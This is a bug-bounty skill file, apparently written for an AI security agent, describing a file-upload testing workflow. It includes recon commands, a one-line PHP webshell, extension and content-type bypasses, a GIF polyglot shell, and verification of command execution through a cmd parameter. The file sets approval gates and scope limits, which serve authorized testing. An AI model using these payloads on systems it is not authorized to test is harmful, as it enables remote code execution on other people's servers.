---
name: bb-file-upload
description: "File-upload testing workflow (ported from HexStrike AI): find upload endpoints, baseline a legitimate upload, test malicious uploads with extension/content-type/polyglot bypasses, then verify execution. Invoke when the target has any file-upload feature. Intrusive — use approval gates and prove execution by effect."
phase: exploitation
offensive: true
tags: [bugbounty, file-upload, webshell, bypass, rce]
---

# File-upload testing

## 1. Reconnaissance — find upload endpoints
```bash
katana -u https://host -d 3 -jc
gau --subs example.com | grep -iE 'upload|file|import|avatar|attach'
paramspider -d example.com
```

## 2. Baseline — a legitimate upload
Upload an allowed file (e.g. a small PNG/PDF), note the stored path, naming scheme
and whether the response leaks the URL. This is the control.

## 3. Malicious upload — bypass techniques
Try, one variation at a time (a blocked one is a dead-end — change the rung):
- **Server-side shells** (only in an authorized lab): `simple.php` `<?php system($_GET['cmd']);?>`, `shell.asp`, `shell.jsp`.
- **Extension tricks**: double `shell.php.txt`, null byte `shell.php%00.txt`, case `shell.PhP`, trailing dot `shell.php.`.
- **Content-Type spoof**: send `image/png` with PHP body.
- **Magic-byte polyglot**: `GIF89a<?php system($_GET['cmd']);?>` as `polyglot.jpg`.

## 4. Post-upload verification — prove by EFFECT
- Fetch the stored file's URL; if code executes, the **effect** is command output
  (`?cmd=id`) — that is the proof, not a 200 on upload.
- Record a finding with the exploit request/response as evidence and `effect` =
  the command output, severity high/critical.

## Discipline
Uploading/executing on the target is intrusive → approval gate. Stay strictly in
the authorized scope. In a bug-bounty program, confirm the program allows upload
RCE testing before dropping a shell; otherwise stop at a safe proof (e.g. a
rendered HTML/stored XSS) and report.

Credit: workflow design adapted from HexStrike AI (MIT); see this folder's NOTICE.
